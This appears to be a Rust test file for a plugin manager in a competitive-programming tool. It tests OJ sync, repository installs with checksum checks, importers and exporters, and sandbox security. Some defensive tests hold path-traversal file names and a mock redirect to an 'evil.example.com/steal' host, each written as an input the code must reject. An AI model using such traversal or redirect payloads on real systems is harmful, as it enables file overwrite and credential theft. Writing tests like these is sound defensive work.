    let manifest = minimal_manifest("luogu-lite", &["www.luogu.com.cn"], false);
    let mock_http = Arc::new(MockHttpClient::new(|_req| {
        ok_json(r#"{ "passed": 321, "submitted": 654, "problems": ["P1001", "P1002"] }"#)
    }));
    let host_ctx = HostContext {
        manifest,
        http_client: mock_http,
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let src = r#"
        module.exports = {
            syncSummary(ctx) {
                const r = host.http.fetch({ url: "https://www.luogu.com.cn/user/" + ctx.handle });
                const d = JSON.parse(r.body);
                return {
                    handle: ctx.handle,
                    solved_count: d.passed,
                    submission_count: d.submitted,
                    solved_problem_keys: d.problems,
                };
            }
        };
    "#;
    let client = OjPluginClient::new(src, &host_ctx);
    let summary = client
        .sync_summary(&OjContext {
            handle: "12345".into(),
        })
        .unwrap();
    assert_eq!(summary.solved_count, 321);
    assert_eq!(summary.submission_count, Some(654));
    assert_eq!(summary.solved_problem_keys, vec!["P1001", "P1002"]);
}

#[test]
fn manager_builtin_override_state_and_repo_sha256() {
    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());

    // Export built-in copy -> becomes LocalOverride
    let exported = mgr.export_builtin_copy("codeforces").unwrap();
    assert!(exported.join("manifest.toml").is_file());
    let list = mgr.list_plugins().unwrap();
    let cf = list.iter().find(|p| p.manifest.id == "codeforces").unwrap();
    assert_eq!(cf.origin, PluginOrigin::LocalOverride);

    // Disable & record error persist across reads
    mgr.set_enabled("codeforces", false).unwrap();
    mgr.record_error("codeforces", "rate limited").unwrap();
    let cf2 = mgr
        .list_plugins()
        .unwrap()
        .into_iter()
        .find(|p| p.manifest.id == "codeforces")
        .unwrap();
    assert!(!cf2.enabled);
    assert_eq!(cf2.last_error.as_deref(), Some("rate limited"));
    mgr.clear_error("codeforces").unwrap();

    // Build a valid community plugin ZIP inside a top-level folder
    let community_zip = make_zip(&[
        (
            "vjudge-plugin/manifest.toml",
            br#"
id = "vjudge"
name = "VJudge"
version = "0.2.0"
entry = "index.js"
capabilities = ["oj_source"]
"#,
        ),
        (
            "vjudge-plugin/index.js",
            b"module.exports = { verify(ctx) { return { ok: true, handle: ctx.handle }; } };",
        ),
    ]);
    let good_sha = sha256_hex(&community_zip);
    let catalog = RepoCatalog {
        name: "Community Repo".into(),
        plugins: vec![RepoPluginEntry {
            id: "vjudge".into(),
            name: "VJudge".into(),
            version: "0.2.0".into(),
            description: "VJudge plugin".into(),
            download_url: "https://repo.example.com/vjudge.zip".into(),
            sha256: good_sha.clone(),
            capabilities: vec![],
            has_ui: false,
            official: false,
            permissions: None,
            provides: Vec::new(),
        }],
    };
    let catalog_json = serde_json::to_string(&catalog).unwrap();
    let zip_clone = community_zip.clone();
    let mock_http = MockHttpClient::new(move |req| {
        if req.url == "https://repo.example.com/index.json" {
            ok_json(&catalog_json)
        } else {
            panic!("unexpected url {}", req.url);
        }
    })
    .with_bytes_handler(move |url| {
        if url == "https://repo.example.com/vjudge.zip" {
            Ok(zip_clone.clone())
        } else {
            panic!("unexpected download url {url}");
        }
    });

    // Default official repo is pre-populated when `plugin_repos.json` does not exist yet.
    assert_eq!(mgr.list_repos().unwrap().len(), 1);
    mgr.add_repo(
        "https://repo.example.com/index.json",
        Some("Community".into()),
    )
    .unwrap();
    assert_eq!(mgr.list_repos().unwrap().len(), 2);

    let fetched = mgr
        .fetch_repo_catalog("https://repo.example.com/index.json", &mock_http)
        .unwrap();
    assert_eq!(fetched.plugins.len(), 1);

    // Mismatched SHA-256 must be rejected
    let mut bad_entry = fetched.plugins[0].clone();
    bad_entry.sha256 = "0".repeat(64);
    let err = mgr
        .install_from_repo_entry(&bad_entry, &mock_http)
        .unwrap_err();
    assert!(
        matches!(err, PluginError::ChecksumMismatch { .. }),
        "got: {err:?}"
    );
    assert_eq!(err.code(), "CHECKSUM_MISMATCH");

    // Matching SHA-256 installs cleanly
    let installed = mgr
        .install_from_repo_entry(&fetched.plugins[0], &mock_http)
        .unwrap();
    assert_eq!(installed.manifest.id, "vjudge");
    assert_eq!(installed.origin, PluginOrigin::Local);

    assert!(
        mgr.remove_repo("https://repo.example.com/index.json")
            .unwrap()
    );
    assert_eq!(mgr.list_repos().unwrap().len(), 1);
}

#[test]
fn scaffold_and_test_plugin_dir() {
    let tmp = tempfile::tempdir().unwrap();
    let tool_dir = tmp.path().join("my-tool");
    init_plugin_scaffold(&tool_dir, ScaffoldKind::Tool).unwrap();
    assert!(tool_dir.join("manifest.toml").is_file());
    assert!(tool_dir.join("index.js").is_file());
    assert!(!tool_dir.join("xcpc-plugin.d.ts").exists());
    let manifest = PluginManifest::from_file(&tool_dir.join("manifest.toml")).unwrap();
    assert_eq!(manifest.name, "My Tool");

    let report = test_plugin_dir(
        &tool_dir,
        "runTool",
        r#"["hello", { "text": "XCPC" }]"#,
        Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        Arc::new(MemoryCredentialStore::new()),
        None,
    )
    .unwrap();
    assert_eq!(report.plugin_id, "my-tool");
    assert_eq!(report.action, "runTool");
    assert_eq!(report.result["blocks"][0]["content"], "Hello, XCPC!");

    let oj_dir = tmp.path().join("my-oj");
    init_plugin_scaffold(&oj_dir, ScaffoldKind::Oj).unwrap();
    let oj_report = test_plugin_dir(
        &oj_dir,
        "verify",
        r#"[{ "handle": "alice" }]"#,
        Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        Arc::new(MemoryCredentialStore::new()),
        None,
    )
    .unwrap();
    assert_eq!(oj_report.result["ok"], true);
    assert_eq!(oj_report.result["handle"], "alice");
}

#[test]
fn render_svg_to_rgba_and_highlight_code_primitives() {
    use crate::render::{highlight_code, svg_to_rgba};

    let svg = r##"<svg xmlns="http://www.w3.org/2000/svg" width="24" height="12"><rect width="24" height="12" fill="#2563eb"/></svg>"##;
    let rgba = svg_to_rgba(svg, 2.0).unwrap();
    assert_eq!(rgba.width, 48);
    assert_eq!(rgba.height, 24);
    let raw = base64::engine::general_purpose::STANDARD
        .decode(&rgba.rgba_base64)
        .unwrap();
    assert_eq!(raw.len(), (48 * 24 * 4) as usize);

    // Highlight C++ code and verify token kinds & lossless text reconstruction
    let cpp = "#include <iostream>\nint main() {\n  // hello\n  const int x = 42;\n  return x;\n}";
    let hl = highlight_code(cpp, "cpp");
    assert_eq!(hl.language, "cpp");
    assert_eq!(hl.lines.len(), 6);
    for (orig, line) in cpp.lines().zip(&hl.lines) {
        let joined: String = line.tokens.iter().map(|t| t.text.as_str()).collect();
        assert_eq!(joined, orig);
    }
    assert!(
        hl.lines[0]
            .tokens
            .iter()
            .any(|t| t.kind == "keyword" && t.text == "#include")
    );
    assert!(
        hl.lines[1]
            .tokens
            .iter()
            .any(|t| t.kind == "type" && t.text == "int")
    );
    assert!(hl.lines[2].tokens.iter().any(|t| t.kind == "comment"));
    assert!(
        hl.lines[3]
            .tokens
            .iter()
            .any(|t| t.kind == "number" && t.text == "42")
    );

    // Verify QuickJS bridge exposes host.render.svgToRgba & host.highlight
    let host_ctx = HostContext {
        manifest: minimal_manifest("hl-test", &[], false),
        http_client: Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let src = r##"
        module.exports = {
            check() {
                const rgba = host.render.svgToRgba(
                    '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10" fill="#10b981"/></svg>',
                    1
                );
                const hl = host.highlight('fn main() { let s = "hi"; }', "rust");
                return { width: rgba.width, height: rgba.height, hasB64: rgba.rgba_base64.length > 0, lang: hl.language, tokens: hl.lines[0].tokens };
            }
        };
    "##;
    let call = PluginRuntime::call_function(src, "check", &[], &host_ctx).unwrap();
    assert_eq!(call.value["width"], 10);
    assert_eq!(call.value["height"], 10);
    assert_eq!(call.value["hasB64"], true);
    assert_eq!(call.value["lang"], "rust");
    let tokens = call.value["tokens"].as_array().unwrap();
    assert!(
        tokens
            .iter()
            .any(|t| t["kind"] == "keyword" && t["text"] == "fn")
    );
    assert!(
        tokens
            .iter()
            .any(|t| t["kind"] == "string" && t["text"] == "\"hi\"")
    );
}

#[test]
fn builtin_plugins_restricted_to_oj_and_local_ui_tool_works() {
    use crate::commands::PluginCommandAction;
    use crate::tool::ToolOutputBlock;

    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());

    // Main repo built-in plugins are restricted to codeforces, atcoder, and xcpc-official; no built-in tools.
    let builtins: Vec<String> = mgr
        .list_plugins()
        .unwrap()
        .into_iter()
        .map(|p| p.manifest.id)
        .collect();
    assert_eq!(
        builtins,
        vec![
            "atcoder".to_string(),
            "codeforces".to_string(),
            "xcpc-official".to_string(),
        ]
    );
    assert!(mgr.list_tools().is_empty());

    // Install a local tool plugin with ui.js and commands.
    let src = tempfile::tempdir().unwrap();
    let plugin_dir = src.path().join("demo-ui-tool");
    std::fs::create_dir_all(&plugin_dir).unwrap();
    std::fs::write(
        plugin_dir.join("manifest.toml"),
        r#"
id = "demo-ui-tool"
name = "Demo UI Tool"
version = "1.0.0"
description = "Test tool with ui.js and command"
entry = "index.js"
ui_entry = "ui.js"
capabilities = ["tool", "commands"]

[[commands]]
id = "open"
title = "Open Demo UI Tool"
context = "global"

[[tools]]
id = "echo"
name = "Echo"
"#,
    )
    .unwrap();
    std::fs::write(
        plugin_dir.join("index.js"),
        r#"
module.exports = {
  runTool(toolId, inputs) {
    return {
      summary: "ok:" + toolId,
      blocks: [{ type: "text", content: String((inputs && inputs.text) || "hi") }]
    };
  },
  runCommand(cmdId) {
    return { type: "open_tool", plugin_id: "demo-ui-tool" };
  }
};
"#,
    )
    .unwrap();
    std::fs::write(
        plugin_dir.join("ui.js"),
        "module.exports = { render(sdk) { return sdk.h(sdk.ui.Text, null, 'hello'); } };",
    )
    .unwrap();

    mgr.install_from_dir(&plugin_dir).unwrap();
    let tools = mgr.list_tools();
    assert_eq!(tools.len(), 1);
    assert_eq!(tools[0].plugin_id, "demo-ui-tool");
    assert!(tools[0].has_ui);
    assert!(!tools[0].is_builtin);

    let ui_src = mgr.read_ui_source("demo-ui-tool").unwrap().unwrap();
    assert!(ui_src.contains("render(sdk)"));

    let out = mgr
        .run_tool(
            "demo-ui-tool",
            "echo",
            serde_json::json!({ "text": "42" }),
            None,
        )
        .unwrap();
    assert_eq!(out.summary.as_deref(), Some("ok:echo"));
    assert!(matches!(out.blocks[0], ToolOutputBlock::Text { ref content, .. } if content == "42"));

    let cmd = mgr
        .run_command("demo-ui-tool", "open", serde_json::json!({}), None)
        .unwrap();
    assert_eq!(
        cmd,
        PluginCommandAction::OpenTool {
            plugin_id: "demo-ui-tool".to_string(),
            tool_id: None,
            initial_inputs: None,
        }
    );
}

#[test]
fn custom_headless_codesnap_svg_tool_with_highlight_and_png() {
    use crate::tool::ToolOutputBlock;

    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());

    let plugin_src = tempfile::tempdir().unwrap();
    std::fs::write(
        plugin_src.path().join("manifest.toml"),
        r#"
id = "codesnap-lite"
name = "CodeSnap Lite"
version = "0.1.0"
entry = "index.js"
capabilities = ["tool"]

[[tools]]
id = "snap"
name = "Render Code Card"
"#,
    )
    .unwrap();
    std::fs::write(
        plugin_src.path().join("index.js"),
        r##"
module.exports = {
  runTool(toolId, inputs) {
    const hl = host.highlight(inputs.code || "", inputs.lang || "cpp");
    const width = 320;
    const height = 40 + hl.lines.length * 20;
    const svg = '<svg xmlns="http://www.w3.org/2000/svg" width="' + width + '" height="' + height + '"><rect width="100%" height="100%" rx="8" fill="#1e293b"/></svg>';
    const pngB64 = host.render.svgToPng(svg, 1.0);
    return {
      summary: "Highlighted " + hl.lines.length + " lines (" + hl.language + ")",
      blocks: [
        { type: "svg", title: "Card SVG", svg, width, height },
        { type: "image", title: "Card PNG", png_base64: pngB64, width, height },
      ],
    };
  },
};
"##,
    )
    .unwrap();

    mgr.install_from_dir(plugin_src.path()).unwrap();
    let res = mgr
        .run_tool(
            "codesnap-lite",
            "snap",
            serde_json::json!({ "code": "int main() { return 0; }", "lang": "cpp" }),
            None,
        )
        .unwrap();
    assert_eq!(res.blocks.len(), 2);
    assert!(matches!(&res.blocks[0], ToolOutputBlock::Svg { .. }));
    match &res.blocks[1] {
        ToolOutputBlock::Image { png_base64, .. } => {
            let bytes = base64::engine::general_purpose::STANDARD
                .decode(png_base64)
                .unwrap();
            assert_eq!(&bytes[..8], b"\x89PNG\r\n\x1a\n");
        }
        other => panic!("expected Image block, got {other:?}"),
    }
}

#[test]
fn commands_context_filtering_and_execution() {
    use crate::commands::PluginCommandAction;

    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());

    let plugin_src = tempfile::tempdir().unwrap();
    std::fs::write(
        plugin_src.path().join("manifest.toml"),
        r#"
id = "cmd-demo"
name = "Cmd Demo"
version = "0.1.0"
entry = "index.js"
capabilities = ["commands"]

[[commands]]
id = "ping"
title = "Ping"
context = "global"

[[commands]]
id = "inspect-prob"
title = "Inspect Problem"
context = "problem"

[[commands]]
id = "inspect-contest"
title = "Inspect Contest"
context = "contest"
"#,
    )
    .unwrap();
    std::fs::write(
        plugin_src.path().join("index.js"),
        r#"
module.exports = {
  runCommand(cmdId, ctx) {
    if (cmdId === "ping") return { type: "message", text: "pong" };
    if (cmdId === "inspect-prob") {
      return {
        type: "tool_result",
        result: {
          blocks: [{ type: "text", content: "prob=" + (ctx && ctx.problem_id) }],
        },
      };
    }
    return { type: "none" };
  },
};
"#,
    )
    .unwrap();

    mgr.install_from_dir(plugin_src.path()).unwrap();

    let global_cmds = mgr.list_commands(Some(CommandContext::Global));
    assert!(
        global_cmds
            .iter()
            .any(|c| c.plugin_id == "cmd-demo" && c.command.id == "ping")
    );
    assert!(
        !global_cmds
            .iter()
            .any(|c| c.plugin_id == "cmd-demo" && c.command.id == "inspect-prob")
    );

    let prob_cmds = mgr.list_commands(Some(CommandContext::Problem));
    assert!(
        prob_cmds
            .iter()
            .any(|c| c.plugin_id == "cmd-demo" && c.command.id == "inspect-prob")
    );
    assert!(
        !prob_cmds
            .iter()
            .any(|c| c.plugin_id == "cmd-demo" && c.command.id == "inspect-contest")
    );

    let msg = mgr
        .run_command("cmd-demo", "ping", serde_json::json!({}), None)
        .unwrap();
    assert_eq!(
        msg,
        PluginCommandAction::Message {
            text: "pong".into()
        }
    );

    let res = mgr
        .run_command(
            "cmd-demo",
            "inspect-prob",
            serde_json::json!({ "problem_id": "a-plus-b" }),
            None,
        )
        .unwrap();
    assert!(matches!(res, PluginCommandAction::ToolResult { .. }));
}

#[test]
fn importer_and_exporter_safe_apply_and_traversal_rejection() {
    use crate::io_ext::{
        DraftSample, ExportContext, ExportFileEntry, ExportOutput, ImportDraft, ImportFileInput,
        ProblemDraft, apply_import_draft, write_export_output,
    };

    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());

    let plugin_src = tempfile::tempdir().unwrap();
    std::fs::write(
        plugin_src.path().join("manifest.toml"),
        r#"
id = "io-demo"
name = "IO Demo"
version = "0.1.0"
entry = "index.js"
capabilities = ["importer", "exporter"]

[[importers]]
id = "simple-txt"
name = "Simple Text"
extensions = [".txt"]

[[exporters]]
id = "simple-bundle"
name = "Simple Bundle"
extension = ".txt"
"#,
    )
    .unwrap();
    std::fs::write(
        plugin_src.path().join("index.js"),
        r#"
module.exports = {
  importPackage(files) {
    const first = files[0] || { text: "Demo Problem" };
    return {
      kind: "problem",
      id: "imported-a-plus-b",
      title: "Imported A+B",
      statement_md: first.text || "Compute A + B.",
      tags: ["math"],
      time_limit: "2s",
      memory_limit: "512MB",
      samples: [{ input: "1 2\n", output: "3\n" }],
      source: { platform: "demo", id: "P100" },
      assets: { "fig.txt": "aGVsbG8=" },
    };
  },
  exportPackage(ctx) {
    return {
      summary: "Exported " + ctx.id,
      files: [
        { path: "meta.json", text: JSON.stringify({ id: ctx.id, title: ctx.title }) },
        { path: "nested/statement.md", text: ctx.statement_md || "" },
      ],
    };
  },
};
"#,
    )
    .unwrap();

    mgr.install_from_dir(plugin_src.path()).unwrap();
    assert_eq!(mgr.list_importers().len(), 1);
    assert_eq!(mgr.list_exporters().len(), 1);

    // 1. Run importer and apply to workspace
    let ws_dir = tempfile::tempdir().unwrap();
    let ws = xcpc_storage::init_workspace(ws_dir.path()).unwrap();

    let draft = mgr
        .run_importer(
            "io-demo",
            "simple-txt",
            &[ImportFileInput {
                name: "a.txt".into(),
                content_base64: String::new(),
                text: Some("Given A and B, output A+B.".into()),
            }],
            Arc::new(MemoryCredentialStore::default()),
        )
        .unwrap();
    let report = apply_import_draft(&ws, &draft).unwrap();
    assert_eq!(report.kind, "problem");
    assert_eq!(report.created_ids, vec!["imported-a-plus-b"]);
    assert!(report.skipped_ids.is_empty());
    assert!(
        ws.root()
            .join("problems/imported-a-plus-b/assets/fig.txt")
            .is_file()
    );
    assert_eq!(
        std::fs::read_to_string(ws.root().join("problems/imported-a-plus-b/samples/01.in"))
            .unwrap(),
        "1 2\n"
    );

    // Second import of same source deduplicates into skipped_ids
    let report2 = apply_import_draft(&ws, &draft).unwrap();
    assert!(report2.created_ids.is_empty());
    assert_eq!(report2.skipped_ids, vec!["imported-a-plus-b"]);

    // Asset path traversal must be rejected with ZipSlip
    let bad_draft = ImportDraft::Problem(ProblemDraft {
        id: Some("evil-prob".into()),
        title: "Evil".into(),
        statement_md: "x".into(),
        editorial_md: None,
        tags: None,
        time_limit: None,
        memory_limit: None,
        samples: vec![DraftSample {
            input: "1\n".into(),
            output: "1\n".into(),
        }],
        source: None,
        assets: Some(BTreeMap::from([(
            "../../escape.txt".to_string(),
            "aGVsbG8=".to_string(),
        )])),
    });
    let err = apply_import_draft(&ws, &bad_draft).unwrap_err();
    assert!(matches!(err, PluginError::ZipSlip(_)), "got: {err:?}");
    assert!(!ws.root().join("problems/evil-prob").exists());

    // Read-only workspace must reject import
    let ro_ws = xcpc_storage::Workspace::open(ws_dir.path(), true).unwrap();
    let ro_err = apply_import_draft(&ro_ws, &draft).unwrap_err();
    assert!(
        matches!(ro_err, PluginError::PermissionDenied { .. }),
        "got: {ro_err:?}"
    );

    // 2. Run exporter and write output safely
    let export_out = mgr
        .run_exporter(
            "io-demo",
            "simple-bundle",
            &ExportContext {
                kind: "problem".into(),
                id: "imported-a-plus-b".into(),
                title: "Imported A+B".into(),
                metadata: serde_json::json!({ "rating": 1200 }),
                statement_md: Some("Given A and B".into()),
                editorial_md: None,
                samples: None,
                pdf_base64: None,
                problems: None,
            },
            None,
            Arc::new(MemoryCredentialStore::default()),
        )
        .unwrap();
    let out_dir = ws.root().join("build/export-demo");
    let written = write_export_output(&ws, &export_out, &out_dir).unwrap();
    assert_eq!(written.len(), 2);
    assert!(out_dir.join("meta.json").is_file());
    assert!(out_dir.join("nested/statement.md").is_file());

    // Export path traversal must be rejected
    let evil_export = ExportOutput {
        files: vec![ExportFileEntry {
            path: "../outside.txt".into(),
            content_base64: None,
            text: Some("pwned".into()),
        }],
        summary: None,
    };
    let exp_err = write_export_output(&ws, &evil_export, &out_dir).unwrap_err();
    assert!(
        matches!(exp_err, PluginError::ZipSlip(_)),
        "got: {exp_err:?}"
    );

    // Read-only workspace must reject exporting into workspace dir
    let ro_exp_err = write_export_output(&ro_ws, &export_out, &out_dir).unwrap_err();
    assert!(
        matches!(ro_exp_err, PluginError::PermissionDenied { .. }),
        "got: {ro_exp_err:?}"
    );
}

#[test]
fn atcoder_pagination_boundary_dedup_verify_503_and_contest_time_guard() {
    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());
    let loaded = mgr.load_plugin("atcoder").unwrap();

    // Build page 1 (500 items, epochs 1000..=1498 plus 2 items sharing boundary epoch 1499).
    let mut page1_items = Vec::with_capacity(500);
    for i in 0..498usize {
        let id = 10_000 + i;
        let epoch = 1000 + i;
        page1_items.push(format!(
            r#"{{"id":{id},"epoch_second":{epoch},"problem_id":"abc350_a","contest_id":"abc350","result":"AC","language":"C++"}}"#
        ));
    }
    page1_items.push(r#"{"id":10498,"epoch_second":1499,"problem_id":"abc350_b","contest_id":"abc350","result":"WA","language":"C++"}"#.into());
    page1_items.push(r#"{"id":10499,"epoch_second":1499,"problem_id":"abc350_b","contest_id":"abc350","result":"AC","language":"C++"}"#.into());
    let page1_body = format!("[{}]", page1_items.join(","));

    // Page 2 (from_second=1499): repeats 10498 & 10499 at epoch 1499, adds 10500 & 10501 at epoch 1499, plus 10502 at epoch 1500.
    let page2_body = r#"[
        {"id":10498,"epoch_second":1499,"problem_id":"abc350_b","contest_id":"abc350","result":"WA","language":"C++"},
        {"id":10499,"epoch_second":1499,"problem_id":"abc350_b","contest_id":"abc350","result":"AC","language":"C++"},
        {"id":10500,"epoch_second":1499,"problem_id":"abc350_c","contest_id":"abc350","result":"AC","language":"C++"},
        {"id":10501,"epoch_second":1499,"problem_id":"abc350_d","contest_id":"abc350","result":"AC","language":"C++"},
        {"id":10502,"epoch_second":1500,"problem_id":"abc350_e","contest_id":"abc350","result":"AC","language":"C++"}
    ]"#;

    let mock_http = Arc::new(MockHttpClient::new(move |req| {
        if req.url.contains("from_second=0") {
            ok_json(&page1_body)
        } else if req.url.contains("from_second=1499") {
            ok_json(page2_body)
        } else if req.url.contains("problems.json") {
            ok_json("[]")
        } else if req.url.contains("problem-models.json") {
            ok_json("{}")
        } else if req.url == "https://atcoder.jp/users/outage_user/history/json" {
            ok_json("[]")
        } else if req.url == "https://atcoder.jp/users/outage_user" {
            Ok(HttpResponse {
                status: 503,
                headers: BTreeMap::new(),
                body: "Service Unavailable".into(),
                body_base64: None,
            })
        } else if req.url == "https://atcoder.jp/contests/" {
            Ok(HttpResponse {
                status: 200,
                headers: BTreeMap::new(),
                body: r##"
                    <div id="contest-table-upcoming"><table><tbody>
                      <tr>
                        <td>TBD</td>
                        <td><a href="/contests/bad_time">Broken Time Contest</a></td>
                        <td>01:40</td>
                      </tr>
                      <tr>
                        <td>2026-12-01 21:00:00+0900</td>
                        <td><a href="/contests/abc401">AtCoder Beginner Contest 401</a></td>
                        <td>01:40</td>
                      </tr>
                    </tbody></table></div>
                "##
                .into(),
                body_base64: None,
            })
        } else {
            panic!("unexpected url: {}", req.url);
        }
    }));

    let host_ctx = HostContext {
        manifest: loaded.info.manifest.clone(),
        http_client: mock_http,
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let client = OjPluginClient::new(&loaded.entry_source, &host_ctx);

    let batch = client
        .sync_submissions(
            &OjContext {
                handle: "chokudai".into(),
            },
            None,
        )
        .unwrap();
    assert_eq!(batch.submissions.len(), 503);
    assert_eq!(batch.next_cursor.as_deref(), Some("1500"));
    let unique_ids: std::collections::HashSet<&str> = batch
        .submissions
        .iter()
        .map(|s| s.submission_id.as_str())
        .collect();
    assert_eq!(unique_ids.len(), 503);
    assert!(unique_ids.contains("10500"));
    assert!(unique_ids.contains("10501"));
    assert!(unique_ids.contains("10502"));

    // Verify distinguishes 503 from 404.
    let v503 = client
        .verify(&OjContext {
            handle: "outage_user".into(),
        })
        .unwrap();
    assert!(!v503.ok);
    assert_eq!(
        v503.message.as_deref(),
        Some("AtCoder 服务暂时不可用，请稍后重试")
    );

    // fetchContests skips unparseable timeText row instead of emitting start_time: 0.
    let contests = client
        .fetch_contests(&OjContext {
            handle: String::new(),
        })
        .unwrap();
    assert_eq!(contests.len(), 1);
    assert_eq!(contests[0].contest_id, "abc401");
    assert!(contests[0].start_time > 0);
}

#[test]
fn codeforces_testing_cursor_guard_and_mid_pagination_retry() {
    use std::sync::atomic::{AtomicUsize, Ordering};

    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());
    let loaded = mgr.load_plugin("codeforces").unwrap();

    // Case 1: TESTING submission in the middle (105=OK, 104=TESTING, 103=OK) -> cursor stops at 103.
    let http1 = Arc::new(MockHttpClient::new(|_req| {
        ok_json(
            r#"{"status":"OK","result":[
                {"id":105,"creationTimeSeconds":1700000105,"verdict":"OK","problem":{"contestId":1999,"index":"A","name":"P1"}},
                {"id":104,"creationTimeSeconds":1700000104,"verdict":"TESTING","problem":{"contestId":1999,"index":"B","name":"P2"}},
                {"id":103,"creationTimeSeconds":1700000103,"verdict":"OK","problem":{"contestId":1999,"index":"C","name":"P3"}}
            ]}"#,
        )
    }));
    let ctx1 = HostContext {
        manifest: loaded.info.manifest.clone(),
        http_client: http1,
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let client1 = OjPluginClient::new(&loaded.entry_source, &ctx1);
    let batch1 = client1
        .sync_submissions(
            &OjContext {
                handle: "tourist".into(),
            },
            Some("100"),
        )
        .unwrap();
    assert_eq!(batch1.submissions.len(), 3);
    assert_eq!(batch1.next_cursor.as_deref(), Some("103"));

    // Case 2: Transient failure on page 2 recovers via retry.
    let mut page1 = Vec::with_capacity(1000);
    for i in 0..1000i64 {
        let id = 2000 - i;
        page1.push(format!(
            r#"{{"id":{id},"creationTimeSeconds":1700000000,"verdict":"OK","problem":{{"contestId":1999,"index":"A","name":"P"}}}}"#
        ));
    }
    let page1_json = format!(r#"{{"status":"OK","result":[{}]}}"#, page1.join(","));
    let page2_attempts = Arc::new(AtomicUsize::new(0));
    let attempts_clone = Arc::clone(&page2_attempts);
    let http2 = Arc::new(MockHttpClient::new(move |req| {
        if req.url.contains("from=1&count=1000") {
            ok_json(&page1_json)
        } else if req.url.contains("from=1001&count=1000") {
            let n = attempts_clone.fetch_add(1, Ordering::SeqCst);
            if n == 0 {
                ok_json(r#"{"status":"FAILED","comment":"Call limit exceeded"}"#)
            } else {
                ok_json(
                    r#"{"status":"OK","result":[{"id":1000,"creationTimeSeconds":1700000000,"verdict":"OK","problem":{"contestId":1999,"index":"A","name":"P"}}]}"#,
                )
            }
        } else {
            panic!("unexpected url {}", req.url);
        }
    }));
    let ctx2 = HostContext {
        manifest: loaded.info.manifest.clone(),
        http_client: http2,
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let client2 = OjPluginClient::new(&loaded.entry_source, &ctx2);
    let batch2 = client2
        .sync_submissions(
            &OjContext {
                handle: "tourist".into(),
            },
            None,
        )
        .unwrap();
    assert_eq!(batch2.submissions.len(), 1001);
    assert_eq!(batch2.next_cursor.as_deref(), Some("2000"));
    assert_eq!(page2_attempts.load(Ordering::SeqCst), 2);
}

#[test]
fn security_redirect_whitelist_kv_traversal_repo_id_and_unpremultiplied_png() {
    // 1. Redirect to non-whitelisted host must be blocked with DomainNotAllowed.
    let manifest = minimal_manifest("redir-test", &["allowed.example.com"], false);
    let mock_http = Arc::new(MockHttpClient::new(|req| {
        if req.url == "https://allowed.example.com/start" {
            Ok(HttpResponse {
                status: 302,
                headers: BTreeMap::from([(
                    "location".to_string(),
                    "https://evil.example.com/steal".to_string(),
                )]),
                body: String::new(),
                body_base64: None,
            })
        } else {
            panic!("should never follow redirect to {}", req.url);
        }
    }));
    let host_ctx = HostContext {
        manifest,
        http_client: mock_http,
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let src = r#"
        module.exports = {
            go() {
                return host.http.fetch({ url: "https://allowed.example.com/start" });
            }
        };
    "#;
    let err = PluginRuntime::call_function(src, "go", &[], &host_ctx).unwrap_err();
    assert!(
        matches!(err, PluginError::DomainNotAllowed { ref host, .. } if host == "evil.example.com"),
        "expected DomainNotAllowed for evil.example.com, got: {err:?}"
    );

    // 2. Cross-host redirect between two whitelisted hosts must strip credential headers.
    let mut manifest2 = minimal_manifest("redir-cred", &["a.example.com", "b.example.com"], false);
    manifest2
        .credentials
        .push(crate::manifest::CredentialFieldSpec {
            key: "api_key".into(),
            label: "API Key".into(),
            description: None,
            secret: true,
            required: false,
            placeholder: None,
        });
    let creds = Arc::new(MemoryCredentialStore::new());
    creds.set("redir-cred", "api_key", "super-secret").unwrap();
    let mock_http2 = Arc::new(MockHttpClient::new(|req| {
        if req.url == "https://a.example.com/auth" {
            Ok(HttpResponse {
                status: 302,
                headers: BTreeMap::from([(
                    "location".to_string(),
                    "https://b.example.com/final".to_string(),
                )]),
                body: String::new(),
                body_base64: None,
            })
        } else if req.url == "https://b.example.com/final" {
            ok_json(r#"{"ok":true}"#)
        } else {
            panic!("unexpected url {}", req.url);
        }
    }));
    let host_ctx2 = HostContext {
        manifest: manifest2,
        http_client: mock_http2.clone(),
        credentials: creds,
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let src2 = r#"
        module.exports = {
            go() {
                return host.http.fetch({
                    url: "https://a.example.com/auth",
                    credentialHeader: { header: "X-Api-Key", key: "api_key" }
                });
            }
        };
    "#;
    let call = PluginRuntime::call_function(src2, "go", &[], &host_ctx2).unwrap();
    assert_eq!(call.value["status"], 200);
    let reqs = mock_http2.recorded_requests();
    assert_eq!(reqs.len(), 2);
    assert_eq!(
        reqs[0].headers.get("X-Api-Key").map(String::as_str),
        Some("super-secret")
    );
    assert!(
